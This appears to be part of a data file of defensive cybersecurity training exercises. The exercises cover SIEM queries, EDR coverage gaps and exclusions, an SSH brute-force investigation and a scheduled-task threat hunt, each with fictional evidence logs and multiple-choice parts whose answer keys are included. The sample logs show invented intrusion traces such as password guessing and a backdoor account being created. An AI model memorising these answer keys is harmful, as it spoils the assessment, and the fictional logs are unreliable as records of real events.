        "Use the evidence on this page: Priya's questions, the log samples and the draft queries.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "questions",
        title: "Priya's five questions",
        kind: "email",
        body:
          "Subject: Questions for Thursday\n\n1. Which accounts and source addresses had failed Windows logons in the last 24 hours, worst first?\n2. How many successful Windows logons per department in the last 24 hours?\n3. Which VIP accounts signed in last week, and how many sign-ins failed?\n4. Which outside addresses did the firewall deny on remote desktop (port 3389), and how often?\n5. Is today's hourly traffic higher than the same weekday last week?\nPlease keep it light on the platform: other analysts share it.\nThanks, Priya",
      },
      {
        id: "fw",
        title: "Firewall log lines (Syslog)",
        kind: "log",
        body:
          "Dec 18 03:12:44 fw01 DENY src=203.0.113.50 dst=10.0.0.5 dport=3389 proto=TCP\nDec 18 03:12:45 fw01 DENY src=203.0.113.50 dst=10.0.0.5 dport=3389 proto=TCP\nDec 18 03:13:02 fw01 DENY src=198.51.100.7 dst=10.0.0.8 dport=445 proto=TCP\nDec 18 03:14:10 fw01 ALLOW src=10.0.0.21 dst=10.0.0.5 dport=443 proto=TCP",
      },
      {
        id: "empty",
        title: "The query that returned nothing",
        kind: "note",
        body:
          "let vips = _GetWatchlist('VipAccounts') | project UserPrincipalName = SearchKey;\nSigninLogs\n| where TimeGenerated > ago(7d)\n| join kind=inner vips on UserPrincipalName\n| summarize Attempts = count() by UserPrincipalName\n\nResult: 0 rows. The watchlist has 14 entries such as Alice.Ng@example.test. SigninLogs holds addresses in lower case, such as alice.ng@example.test.",
      },
    ],
    parts: [
      {
        id: "q1",
        kind: "single",
        lesson: 1,
        prompt: "Question 1 in KQL: which query answers it correctly and cheaply?",
        options: [
          { id: "a", label: "SecurityEvent | where TimeGenerated > ago(24h) | where EventID == 4625 | summarize Failures = count() by TargetAccount, IpAddress | sort by Failures desc" },
          { id: "b", label: "SecurityEvent | where EventID == 4625 | take 20" },
          { id: "c", label: "SecurityEvent | where TargetAccount contains \"a\" | summarize count() | where TimeGenerated > ago(24h)" },
          { id: "d", label: "SecurityEvent | summarize count() by EventID | sort by count_ desc" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: put the time filter first so the engine skips data, filter to the event, then summarize by the columns asked for and sort. take returns an arbitrary sample, not the worst accounts, and summarize drops the TimeGenerated column so a filter on it afterwards fails.",
      },
      {
        id: "q2",
        kind: "single",
        lesson: 3,
        prompt: "Question 2 in SPL: the department is in a lookup table, hr_users.csv, keyed on user. Which search answers it?",
        options: [
          { id: "a", label: "index=wineventlog EventCode=4624 earliest=-24h | lookup hr_users.csv user AS Account_Name OUTPUT department | stats count BY department" },
          { id: "b", label: "index=* EventCode=4624 | transaction Account_Name | stats count BY department" },
          { id: "c", label: "index=wineventlog | join Account_Name [search index=* earliest=-30d] | stats count" },
          { id: "d", label: "index=wineventlog EventCode=4624 | stats count BY department earliest=-24h" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a lookup enriches events from a small reference table at search time and is cheaper than a join over a subsearch. The department is not in the events, so option d finds no field to group by, and a join subsearch is cut off at its limits. Lesson 2 adds that naming the index and a time range keeps searches quick.",
      },
      {
        id: "emptycause",
        kind: "multi",
        lesson: 3,
        prompt: "Question 3 returned 0 rows. Which are true of the draft query and the fix? Choose all that apply.",
        options: [
          { id: "case", label: "The watchlist values have capital letters and SigninLogs has lower case, so the join keys never match" },
          { id: "lower", label: "Applying tolower() to both sides before the join makes the keys comparable" },
          { id: "silent", label: "A join on keys that do not match returns an empty result without an error, so the check is to count rows on each side" },
          { id: "filter", label: "Both sides should be filtered before the join, and the smaller table should be the left side" },
          { id: "leftanti", label: "Changing to kind=leftanti would return the VIP sign-ins" },
          { id: "bug", label: "An empty result proves no VIP signed in last week" },
        ],
        answer: ["case", "lower", "silent", "filter"],
        explanation:
          "Lesson 3: joining on keys with different cases silently gives an empty result, so lower-case both sides (the lesson's own example does) and check the row count on each side. Filter before joining and keep the smaller table on the left. leftanti keeps rows with no match, which is the opposite of what Priya asked.",
      },
      {
        id: "parse",
        kind: "single",
        lesson: 4,
        prompt: "Question 4: which KQL pulls the source address and destination port out of the DENY lines and counts denies for port 3389?",
        options: [
          { id: "a", label: "Syslog | where TimeGenerated > ago(1d) and SyslogMessage startswith \"DENY\" | parse SyslogMessage with \"DENY src=\" Src \" dst=\" Dst \" dport=\" DstPort:int \" proto=\" Proto | where DstPort == 3389 | summarize Denies = count() by Src | sort by Denies desc" },
          { id: "b", label: "Syslog | where SyslogMessage contains \"3389\" | summarize count()" },
          { id: "c", label: "Syslog | extend Src = extract(\".*\", 0, SyslogMessage) | summarize count() by Src" },
          { id: "d", label: "Syslog | parse SyslogMessage with * \"src=\" Src | take 1" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: parse matches the fixed pattern and gives named columns, a typed DstPort lets you filter it as a number, and the time filter keeps the scan small. The greedy .* pattern matches the whole line, and contains \"3389\" also matches text that is not the port. Also count lines the parse missed, for example with isempty(Src), so you know what your parsing skipped.",
      },
      {
        id: "baseline",
        kind: "single",
        lesson: 3,
        prompt: "Question 5 asks whether today's hourly traffic is higher than the same weekday last week. What is the right approach?",
        options: [
          { id: "a", label: "Count by hour with bin(TimeGenerated, 1h) for today and for the same weekday last week, then compare the two, so \"higher\" has a baseline" },
          { id: "b", label: "Count today's total and say whether it feels like a lot" },
          { id: "c", label: "Use a daily bucket for both days so there is one number each" },
          { id: "d", label: "Use a one-second bucket so no detail is lost" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: bucket the events (bin in KQL, timechart span=1h in SPL) and compare against a baseline, because without one \"a lot\" is only a feeling. A daily bucket is too coarse to see an hourly pattern and a one-second bucket is too fine to read.",
      },
      {
        id: "cost",
        kind: "table",
        lesson: 5,
        prompt: "Priya asked for light queries. For each costly habit in the draft queries, pick the cheaper replacement.",
        columns: ["Costly habit", "Replace with"],
        rows: [
          { id: "contains", label: "where Account contains \"admin\" in KQL, to match the whole word", cells: [{ id: "contains", column: "Replace with" }] },
          { id: "transaction", label: "transaction by session_id in SPL, only to get each session's start, end and count", cells: [{ id: "transaction", column: "Replace with" }] },
          { id: "indexstar", label: "index=* with no sourcetype over a long range", cells: [{ id: "indexstar", column: "Replace with" }] },
          { id: "bigjoin", label: "A join of two full tables just to add a department name", cells: [{ id: "bigjoin", column: "Replace with" }] },
        ],
        options: [
          { id: "has", label: "has, a term match" },
          { id: "stats", label: "stats ... by session_id with earliest() and latest()" },
          { id: "narrow", label: "Name the index, sourcetype and time range" },
          { id: "lookup", label: "A lookup or watchlist" },
          { id: "take", label: "take 10, and call it the answer" },
        ],
        answer: { contains: "has", transaction: "stats", indexstar: "narrow", bigjoin: "lookup" },
        explanation:
          "Lesson 5: prefer has over contains, a plain stats over transaction, name the index and sourcetype rather than searching everything, and use a lookup or watchlist rather than a large join. Test with take or head, but a sample is never the final answer.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 5,
        prompt: "Put the way to build one of these queries in order.",
        items: [
          { id: "save", label: "If it will run often and scans a lot, save the result as a scheduled summary or saved search" },
          { id: "question", label: "Write down the question and the cheapest data source that can answer it" },
          { id: "widen", label: "Widen the time range once the counts at each stage look right" },
          { id: "small", label: "Try a one-hour window with take 10 or head 10 to confirm the logic" },
          { id: "check", label: "Check the row count at each stage, especially around a join" },
        ],
        answer: ["question", "small", "check", "widen", "save"],
        explanation:
          "Lesson 5: write the question and pick the cheapest source first, test small before scaling, check how many rows each stage produces, widen the range afterwards and save heavy, repeated work so it is done once. Make the query right first, then make it fast.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "edr-operations-and-response-at-scale",
    slug: "fix-edr-coverage-gaps-and-exclusions",
    ticket: {
      id: "REQ-4115",
      title: "Fix EDR Coverage Gaps and Risky Exclusions",
      priority: "High",
      from: "Dana Whitfield, Head of IT Security, Northwind Dental Group",
      request:
        "The EDR console shows 40 servers with no working sensor, and the file-server team added an exclusion that covers a whole drive. Work out how big the gap really is, fix the gaps in the right order, tighten the exclusion and collect evidence safely from one suspect server.",
      requirements: [
        "Use the evidence on this page: the coverage export, the gap list, the exclusion review and the suspect-host note.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "coverage",
        title: "Coverage export (servers)",
        kind: "table",
        body:
          "Source                          Servers\nActive Directory computers       120\nEDR device list (ever seen)       92\n  sensor health Active            80\n  sensor health Inactive           8\n  sensor health Impaired comms     4\nNever seen by the EDR service     28\n\nNote: 28 + 8 + 4 = 40 servers with no working sensor.",
      },
      {
        id: "gaps",
        title: "Four of the 40 gaps",
        kind: "table",
        body:
          "Server      Role                      Detail\nDC02        Domain controller         Sensor Inactive for 21 days. Traffic to the EDR cloud service is blocked at the new proxy.\nSQL-PRD02   Production database       Built last week. Never onboarded; not in the build image.\nFS-OLD01    Legacy file server        Windows Server 2008 R2. Vendor sensor does not support it. Owner: Finance.\nPRINT03     Print server              Last seen 40 days ago. CMDB says decommissioned in October.",
      },
      {
        id: "exclusion",
        title: "Exclusion review",
        kind: "log",
        body:
          "PS> (Get-MpPreference).ExclusionPath\nD:\\\n\nTicket: none. Added by: file-server team. Reason given: \"backup agent scans were slow\".\nVendor documentation for the backup agent lists one folder to exclude: D:\\BackupAgent\\Cache\nD: also holds the department shares (D:\\Shares).",
      },
      {
        id: "suspect",
        title: "Suspect host note",
        kind: "note",
        body:
          "APP-FIN02 (finance application server) shows an unknown process, svc_update.exe, started from C:\\ProgramData with a connection to an external address. The sensor on APP-FIN02 is healthy. Dana: \"I cannot walk to the data centre. Collect what you need from the console.\"",
      },
    ],
    parts: [
      {
        id: "coverage",
        kind: "single",
        lesson: 5,
        prompt: "Dana asks what percentage of servers are really covered. Which figure is right?",
        options: [
          { id: "a", label: "92 of 120, about 77%, because 92 servers appear in the EDR console" },
          { id: "b", label: "80 of 120, about 67%, because only servers with a healthy, reporting sensor count, measured against the Active Directory list" },
          { id: "c", label: "80 of 92, about 87%, measured against the EDR's own device list" },
          { id: "d", label: "100%, because every server has been given a sensor installer" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: coverage is the share of real machines with a healthy, reporting sensor, and you need an independent list such as Active Directory to measure it. The EDR's own list cannot show machines it has never seen, and an inactive or impaired sensor protects nothing.",
      },
      {
        id: "causes",
        kind: "table",
        lesson: 5,
        prompt: "For each of the four gaps, pick the right next step.",
        columns: ["Server", "Next step"],
        rows: [
          { id: "dc02", label: "DC02: sensor inactive for 21 days, proxy blocks the EDR cloud service", cells: [{ id: "dc02", column: "Next step" }] },
          { id: "sql", label: "SQL-PRD02: built last week, never onboarded", cells: [{ id: "sql", column: "Next step" }] },
          { id: "fs", label: "FS-OLD01: 2008 R2, sensor not supported", cells: [{ id: "fs", column: "Next step" }] },
          { id: "print", label: "PRINT03: not seen for 40 days, decommissioned in the CMDB", cells: [{ id: "print", column: "Next step" }] },
        ],
        options: [
          { id: "path", label: "Allow the sensor's cloud endpoints through the proxy, then confirm it reports" },
          { id: "onboard", label: "Onboard it now and add onboarding to the build image" },
          { id: "accept", label: "Record an accepted risk with an owner and review date, and use network monitoring, network isolation and extra logging instead" },
          { id: "retire", label: "Retire it: remove the stale record from the console and the inventory" },
          { id: "ignore", label: "Ignore it, a quiet server is a safe server" },
        ],
        answer: { dc02: "path", sql: "onboard", fs: "accept", print: "retire" },
        explanation:
          "Lesson 1 and lesson 5: a proxy that blocks the sensor's cloud endpoints leaves a server silently blind, so fix the network path. A never-onboarded server needs onboarding, and the build image fix stops the gap coming back. A machine that cannot run a sensor gets compensating controls and a recorded, owned accepted risk. A decommissioned machine is retired, not chased. An inactive sensor on a server is a blind spot, not a quiet server.",
      },
      {
        id: "priority",
        kind: "single",
        lesson: 5,
        prompt: "You can fix only one of the 40 gaps today. Which comes first?",
        options: [
          { id: "a", label: "A spare laptop in the stockroom with no sensor" },
          { id: "b", label: "DC02, the domain controller whose sensor has been silent for 21 days" },
          { id: "c", label: "PRINT03, because it has been missing longest" },
          { id: "d", label: "Whichever is quickest to fix" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: rank gaps by risk. Servers, domain controllers and machines holding sensitive data come before a spare laptop, and a decommissioned machine is a records clean-up, not a risk.",
      },
      {
        id: "findgaps",
        kind: "single",
        lesson: 2,
        prompt: "Which hunting query lists servers whose latest record shows a sensor that is not Active in the last seven days?",
        options: [
          { id: "a", label: "DeviceInfo | where Timestamp > ago(7d) | summarize arg_max(Timestamp, *) by DeviceId | project DeviceName, OSPlatform, OnboardingStatus, SensorHealthState, Timestamp | where SensorHealthState != \"Active\"" },
          { id: "b", label: "DeviceProcessEvents | summarize count() by DeviceName" },
          { id: "c", label: "DeviceInfo | where SensorHealthState == \"Active\"" },
          { id: "d", label: "DeviceInfo | where SensorHealthState != \"Active\" | take 10, and treat the ten rows as the whole answer" },
        ],
        answer: "a",
        explanation:
          "Lessons 2 and 5: filter by time first, take each device's latest record with arg_max so old records do not mislead, and filter on the health state. A query on process events only lists machines that are producing events. Remember that no query can show a server the console has never seen, which is why you compare with Active Directory.",
      },
      {
        id: "exclusion",
        kind: "multi",
        lesson: 4,
        prompt: "The exclusion D:\\ was added with no ticket. Which statements are true? Choose all that apply.",
        options: [
          { id: "unscanned", label: "Everything under D:\\, including the department shares, is skipped by the scanner" },
          { id: "hide", label: "An attacker who can write to a share can place malware where the scanner will not look" },
          { id: "vendor", label: "The fix is to exclude only the vendor's documented folder, D:\\BackupAgent\\Cache, and record an owner, a reason, a ticket and a review date" },
          { id: "keep", label: "It is fine to keep, because slow scans are a good enough reason to exclude a whole drive" },
          { id: "tamper", label: "Tamper protection means the exclusion cannot be harmful" },
        ],
        answer: ["unscanned", "hide", "vendor"],
        explanation:
          "Lesson 4: an exclusion is also a place for malware to hide. Keep exclusions narrow (a specific folder or process), use the vendor's published list for the product, and give each one an owner, a reason, a ticket and a review date. Tamper protection stops the setting being changed without authority; it does not make a bad exclusion safe.",
      },
      {
        id: "liveresponse",
        kind: "order",
        lesson: 3,
        prompt: "Put the steps for APP-FIN02 in order.",
        items: [
          { id: "release", label: "Release isolation only when the incident lead agrees" },
          { id: "collect", label: "Collect svc_update.exe, record its hash and collect the relevant logs" },
          { id: "isolate", label: "Isolate the host, because it may be sending data out" },
          { id: "note", label: "Write a note of the time, analyst, commands run and files taken" },
          { id: "list", label: "Open live response and list running processes and network connections, noting the process path and parent" },
        ],
        answer: ["isolate", "list", "collect", "note", "release"],
        explanation:
          "Lesson 3: isolation cuts the host off from the network but keeps its link to the EDR service, so live response still works. Capture the volatile evidence (processes and connections) before files, record what you collected and what you did, and release isolation only when the incident lead agrees.",
      },
      {
        id: "role",
        kind: "single",
        lesson: 3,
        prompt: "Eight analysts want the right to run live response on every server. What is the safest way to grant it?",
        options: [
          { id: "a", label: "Give all eight the response role so nobody waits" },
          { id: "b", label: "Give the live response role to the few responders who need it, keep the rest on a read-only role, and require multi-factor authentication" },
          { id: "c", label: "Share one admin account for live response so actions are easy to find" },
          { id: "d", label: "Let every analyst upload their own scripts to the library" },
        ],
        answer: "b",
        explanation:
          "Lessons 1 and 3: whoever can run commands on every endpoint can do great damage, and an attacker with one stolen account would have a shell on every machine. Use role-based access with separate view and respond roles and multi-factor authentication. Approved scripts come from a reviewed library that only a few people can add to.",
      },
      {
        id: "detection",
        kind: "single",
        lesson: 4,
        prompt: "Dana wants a new custom detection, \"an Office application starts PowerShell\", to isolate the device automatically from day one. What do you do?",
        options: [
          { id: "a", label: "Turn on automatic isolation straight away so response is fast" },
          { id: "b", label: "Run the query as a hunt over the last 30 days, tune it, start with alert only, and add automatic actions only after it has run cleanly for a while" },
          { id: "c", label: "Match on the file name of one known malicious document, which is easy to write" },
          { id: "d", label: "Do not write custom detections, because built-in ones are enough" },
        ],
        answer: "b",
        explanation:
          "Lesson 4: test a query as a hunt first, start with alert only, and add actions such as isolation only after clean runs, because a wrong automatic isolation of a server is an outage. Match behaviour rather than a file name an attacker can change.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "linux-and-application-logs",
    slug: "investigate-repeated-ssh-failures",
    ticket: {
      id: "INC-4030",
      title: "Investigate Repeated SSH Failures",
      priority: "Normal",
      from: "Tomas Novak, Web Team Lead",
      request:
        "The Linux web server shows many failed SSH attempts. Check the logs and tell us who tried and whether anyone got in.",
      requirements: [
        "Use the evidence on this page: the server details, the log excerpts and the counts Tomas pasted in.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "host",
        title: "Server details",
        kind: "note",
        body:
          "web01 runs Ubuntu 24.04 (Debian family) with OpenSSH. Internet-facing. Patched and rebooted on 14 December.\n\n$ ls /var/log/auth.log /var/log/secure 2>/dev/null\n/var/log/auth.log\n\n$ ls -ld /var/log/journal\nls: cannot access '/var/log/journal': No such file or directory\n\n$ grep -E '^\\s*Storage' /etc/systemd/journald.conf\n#Storage=auto\n\n$ sudo sshd -T | grep -E '^(passwordauthentication|permitrootlogin|loglevel)'\npasswordauthentication yes\npermitrootlogin yes\nloglevel INFO",
      },
      {
        id: "excerpt",
        title: "Excerpt from /var/log/auth.log (16 December)",
        kind: "log",
        body:
          "Dec 16 02:11:03 web01 sshd[2101]: Failed password for invalid user admin from 192.0.2.44 port 52114 ssh2\nDec 16 02:11:09 web01 sshd[2101]: Failed password for invalid user test from 192.0.2.44 port 52120 ssh2\nDec 16 02:11:15 web01 sshd[2104]: Failed password for root from 192.0.2.44 port 52131 ssh2\nDec 16 02:14:20 web01 sshd[2188]: Failed password for deploy from 192.0.2.44 port 52190 ssh2\nDec 16 02:14:27 web01 sshd[2188]: Accepted password for deploy from 192.0.2.44 port 52201 ssh2\nDec 16 02:14:27 web01 sshd[2188]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)\nDec 16 02:15:10 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -m support\nDec 16 09:17:41 web01 sshd[2390]: Accepted publickey for alice from 198.51.100.23 port 40122 ssh2\nDec 16 09:20:11 web01 sshd[2412]: Failed password for invalid user oracle from 198.51.100.77 port 61004 ssh2",
      },
      {
        id: "counts",
        title: "Failed attempts by source (last 24 hours)",
        kind: "table",
        body:
          "Count  Source\n 1412  192.0.2.44\n  311  198.51.100.77\n   58  192.0.2.199\n\nLogin check:\n  192.0.2.44      -> 1 Accepted (deploy, 02:14:27)\n  198.51.100.77   -> no Accepted lines\n  192.0.2.199     -> no Accepted lines",
      },
      {
        id: "rotation",
        title: "Rotation settings",
        kind: "log",
        body:
          "$ cat /etc/logrotate.d/rsyslog   (extract)\n/var/log/syslog\n/var/log/auth.log\n{\n    weekly\n    rotate 4\n    compress\n}\n\n$ ls /var/log/auth.log*\nauth.log  auth.log.1  auth.log.2.gz  auth.log.3.gz  auth.log.4.gz",
      },
    ],
    parts: [
      {
        id: "where",
        kind: "table",
        lesson: 1,
        prompt: "Match each question to where the answer lives on web01.",
        columns: ["Question", "Where to look"],
        rows: [
          { id: "auth", label: "SSH and sudo events as text on this Ubuntu server", cells: [{ id: "auth", column: "Where to look" }] },
          { id: "failed", label: "The binary record of failed logins", cells: [{ id: "failed", column: "Where to look" }] },
          { id: "ok", label: "The binary record of successful logins", cells: [{ id: "ok", column: "Where to look" }] },
          { id: "rhel", label: "The same text log on a RHEL-family server", cells: [{ id: "rhel", column: "Where to look" }] },
        ],
        options: [
          { id: "authlog", label: "/var/log/auth.log" },
          { id: "lastb", label: "lastb (reads /var/log/btmp)" },
          { id: "last", label: "last (reads /var/log/wtmp)" },
          { id: "secure", label: "/var/log/secure" },
          { id: "kern", label: "/var/log/kern.log" },
        ],
        answer: { auth: "authlog", failed: "lastb", ok: "last", rhel: "secure" },
        explanation:
          "Lesson 1: Debian-family systems write authentication events to auth.log and RHEL-family systems to secure. wtmp and btmp are binary, so read them with last and lastb rather than cat. kern.log holds kernel messages.",
      },
      {
        id: "journal",
        kind: "single",
        lesson: 2,
        prompt: "Which command shows SSH service entries from the last 24 hours on web01 in a form you can pipe?",
        options: [
          { id: "a", label: "sudo journalctl -u sshd --since \"24 hours ago\" --no-pager" },
          { id: "b", label: "sudo journalctl -u ssh --since \"24 hours ago\" --no-pager" },
          { id: "c", label: "sudo cat /var/log/wtmp" },
          { id: "d", label: "sudo journalctl -k" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: the unit is named ssh on Debian-family systems and sshd on RHEL-family ones, and the wrong name returns nothing, which people mistake for no logs. -k shows kernel messages only, and wtmp is binary.",
      },
      {
        id: "count",
        kind: "single",
        lesson: 5,
        prompt: "Which pipeline counts failed SSH logins by source address, even when the line has \"invalid user\" in it?",
        options: [
          { id: "a", label: "grep \"Failed password\" /var/log/auth.log | awk '{for(i=1;i<=NF;i++) if($i==\"from\") print $(i+1)}' | sort | uniq -c | sort -rn | head" },
          { id: "b", label: "grep \"Failed password\" /var/log/auth.log | awk '{print $11}' | uniq -c | head" },
          { id: "c", label: "grep -c \"Failed password\" /var/log/auth.log" },
          { id: "d", label: "grep -v \"Failed password\" /var/log/auth.log | sort | head" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: the address follows the word from, but its field position changes for invalid users, so match on the word and take the next field. Sort before uniq -c because uniq only collapses adjacent duplicates, and sort -rn ranks the result. grep -c gives one total with no sources.",
      },
      {
        id: "findings",
        kind: "multi",
        lesson: 3,
        prompt: "What do the excerpt and the counts show? Choose all that apply.",
        options: [
          { id: "got-in", label: "Someone got in: deploy logged in from 192.0.2.44 at 02:14:27, a few seconds after a failed attempt on the same account" },
          { id: "guess", label: "The failures against admin, test, root and deploy from one address look like password guessing" },
          { id: "sudo", label: "After logging in, deploy used sudo to run useradd for a new account called support, which needs follow-up" },
          { id: "alice", label: "alice's accepted public key login from 198.51.100.23 is a different pattern and is not suspicious on its own" },
          { id: "noone", label: "Nobody got in, because 1412 failures is a lot and the attack failed" },
          { id: "data", label: "The useradd line proves customer data was stolen" },
        ],
        answer: ["got-in", "guess", "sudo", "alice"],
        explanation:
          "Lesson 3: failed attempts are normal on an internet-facing server; a success after many failures is the event to investigate, and sudo records show what the account did next. Check alice's login against what you expect, but a key login is not the same pattern. The log shows an account was created, not what was taken, and a high count is a place to look, not a conclusion (lesson 5).",
      },
      {
        id: "focus",
        kind: "single",
        lesson: 5,
        prompt: "Which source deserves the most attention, and why?",
        options: [
          { id: "a", label: "198.51.100.77, because it is second in the ranking" },
          { id: "b", label: "192.0.2.44, because it has the most failures and also a successful login to deploy" },
          { id: "c", label: "192.0.2.199, because it has the fewest failures and is the hardest to notice" },
          { id: "d", label: "All three equally, because every failed login is an attack" },
        ],
        answer: "b",
        explanation:
          "Lessons 3 and 5: the ranking shows where to look, and the log lines show what happened. Only 192.0.2.44 has a success after the failures, so it comes first. The other two sources have no Accepted lines and are the normal background noise of an internet-facing SSH server.",
      },
      {
        id: "controls",
        kind: "table",
        lesson: 3,
        prompt: "Pick the control that answers each weakness in the server details.",
        columns: ["Weakness", "Control"],
        rows: [
          { id: "pw", label: "passwordauthentication yes, so passwords can be guessed", cells: [{ id: "pw", column: "Control" }] },
          { id: "root", label: "permitrootlogin yes, and root is being attacked", cells: [{ id: "root", column: "Control" }] },
          { id: "repeat", label: "One address makes over a thousand attempts", cells: [{ id: "repeat", column: "Control" }] },
          { id: "who", label: "Anyone on the internet can reach SSH", cells: [{ id: "who", column: "Control" }] },
        ],
        options: [
          { id: "keys", label: "PasswordAuthentication no, with key-based logins" },
          { id: "noroot", label: "PermitRootLogin no" },
          { id: "f2b", label: "fail2ban or an equivalent, with its limits set carefully" },
          { id: "allow", label: "AllowUsers and firewall rules limiting who can connect" },
          { id: "debug", label: "Turn off logging so the file stops growing" },
        ],
        answer: { pw: "keys", root: "noroot", repeat: "f2b", who: "allow" },
        explanation:
          "Lesson 3: move to keys, turn off direct root login, block repeat offenders (a badly built fail2ban rule can lock out real users or be abused to block legitimate addresses), and limit who can connect. Turning logging off removes the evidence.",
      },
      {
        id: "retention",
        kind: "multi",
        lesson: 2,
        prompt: "The server rebooted on 14 December and there is no /var/log/journal. Which statements are true? Choose all that apply.",
        options: [
          { id: "memory", label: "With Storage=auto and no /var/log/journal, the journal lives in memory and is lost at reboot, so journalctl cannot show events from before the 14th" },
          { id: "persist", label: "Setting Storage=persistent (or creating /var/log/journal) keeps the journal across reboots" },
          { id: "files", label: "The text auth.log files are separate from the journal, so rotated copies such as auth.log.2.gz may still cover older days" },
          { id: "forward", label: "Forwarding the logs to a central collector keeps a copy that a compromised host cannot easily change" },
          { id: "nothing", label: "Nothing about the journal can be changed; journald cannot be configured" },
        ],
        answer: ["memory", "persist", "files", "forward"],
        explanation:
          "Lessons 1, 2 and 5: Storage=auto only writes to disk when /var/log/journal exists, so check before an incident. The text logs in /var/log have their own rotation, and logs kept only on a possibly compromised host cannot be fully trusted, so forward important files.",
      },
      {
        id: "evidence",
        kind: "order",
        lesson: 5,
        prompt: "Put the investigation in order.",
        items: [
          { id: "controls", label: "Recommend controls and write up the findings with the commands and counts" },
          { id: "sudo", label: "Read the sudo and account-change lines for the account that logged in" },
          { id: "count", label: "Count failed logins by source, including the rotated files with zgrep" },
          { id: "locate", label: "Find the right log files and check how far back they go" },
          { id: "success", label: "Check whether the top sources have Accepted lines" },
        ],
        answer: ["locate", "count", "success", "sudo", "controls"],
        explanation:
          "Lessons 1, 3 and 5: confirm where the logs are and how far they reach, rank the failures (searching rotated files with zgrep as well as the current one), look for a success from the top sources, then follow what that account did before recommending controls. Work on a copy of the logs if they may become evidence, never edit the original, and write down the commands you used.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "threat-hunting-basics",
    slug: "run-a-small-threat-hunt",
    ticket: {
      id: "REQ-4036",
      title: "Run a Small Threat Hunt",
      priority: "Normal",
      from: "Ben Alvarez, Security Team Lead",
      request:
        "A vendor report says attackers are abusing scheduled tasks to keep access. Hunt for that on our Windows servers and record what you find.",
      requirements: [
        "Use the evidence on this page: Ben's note, the scope and data details, and the stacked results from the SIEM.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ben's note",
        kind: "email",
        body:
          "Subject: Scheduled task hunt\n\nHi,\nVendor report REP-2026-120 says attackers are creating scheduled tasks to survive reboots. We have never looked for this. Can you run a small hunt on the servers this week, time boxed to one day, and write it up? I do not want an open-ended browse through logs. If you find nothing, I still want to know what you covered.\nThanks, Ben",
      },
      {
        id: "scope",
        title: "Scope and data sources",
        kind: "table",
        body:
          "Item | Detail\nServers in scope | 120 Windows servers\nDate range | 2026-11-17 to 2026-12-16 (UTC)\nSecurity event 4698 (task created) | Collected from 80 servers; audit policy Other Object Access Events is off on the other 40\nTask Scheduler Operational log | Off by default; not collected\nProcess creation logs | Collected from all 120 servers, kept 45 days\nSIEM retention | 30 days",
      },
      {
        id: "stack",
        title: "Stacked result: new tasks in 30 days (80 servers with event 4698)",
        kind: "log",
        body:
          "Count  Task name              Creator        Hosts  Action\n 412   BackupNightly          svc-backup       38   C:\\Program Files\\BackupAgent\\run.exe\n 380   AVUpdate               SYSTEM           38   C:\\Program Files\\AVSuite\\update.exe\n  36   PatchWindow            svc-patching     36   C:\\Windows\\System32\\patchtool.exe\n   1   OneDriveSyncHelper     jlee              1   C:\\Users\\jlee\\AppData\\Local\\Temp\\sync.ps1 via powershell.exe -enc ...\n   1   Cleanup_Temp_Files     jordan.admin      1   D:\\Tools\\cleanup.ps1",
      },
      {
        id: "owner",
        title: "Reply from the system owner",
        kind: "email",
        body:
          "Subject: RE: Cleanup_Temp_Files\n\nYes, that one is mine. I set it up on HR-APP-01 last week to clear old export files, and the script lives in D:\\Tools. I know nothing about OneDriveSyncHelper on APP-07.\nJordan",
      },
    ],
    parts: [
      {
        id: "what",
        kind: "single",
        lesson: 1,
        prompt: "Which description fits this work as a threat hunt, rather than something else?",
        options: [
          { id: "a", label: "A person searches the data for a specific idea of attacker behaviour, assuming an attacker may already be inside and without waiting for an alert" },
          { id: "b", label: "Working through the alerts a detection rule has already raised" },
          { id: "c", label: "Running a scanner to list missing patches on the servers" },
          { id: "d", label: "Handling a confirmed compromise by containing and cleaning the hosts" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a hunt is proactive and human-led, starting from an assume-breach mindset. Working a rule's alerts is triage, scanning for weaknesses is vulnerability scanning, and handling a confirmed compromise is incident response.",
      },
      {
        id: "hypothesis",
        kind: "single",
        lesson: 2,
        prompt: "Which hypothesis is specific enough to search for and to prove wrong?",
        options: [
          { id: "a", label: "Attackers are somewhere in the network" },
          { id: "b", label: "If an attacker wants to keep access to our servers, we would see new scheduled tasks created by non-administrative accounts, or tasks that start programs from user-writable folders, in event 4698 and process logs" },
          { id: "c", label: "Any file hash from the vendor report will appear on a server" },
          { id: "d", label: "Something unusual will turn up if we search every log for a month" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: a good hypothesis names a goal, a technique (here T1053.005), the systems and the evidence in a data source. 'Attackers are in the network' cannot be tested, and a single hash is quickly out of date compared with a behaviour.",
      },
      {
        id: "record",
        kind: "table",
        lesson: 2,
        prompt: "Complete the hypothesis record from Ben's note and the scope table.",
        columns: ["Field", "Entry"],
        rows: [
          { id: "technique", label: "ATT&CK technique", cells: [{ id: "technique", column: "Entry" }] },
          { id: "source", label: "Source that inspired it", cells: [{ id: "source", column: "Entry" }] },
          { id: "scope", label: "Scope", cells: [{ id: "scope", column: "Entry" }] },
          { id: "data", label: "Main data source for task creation", cells: [{ id: "data", column: "Entry" }] },
        ],
        options: [
          { id: "t1053", label: "T1053.005 Scheduled Task" },
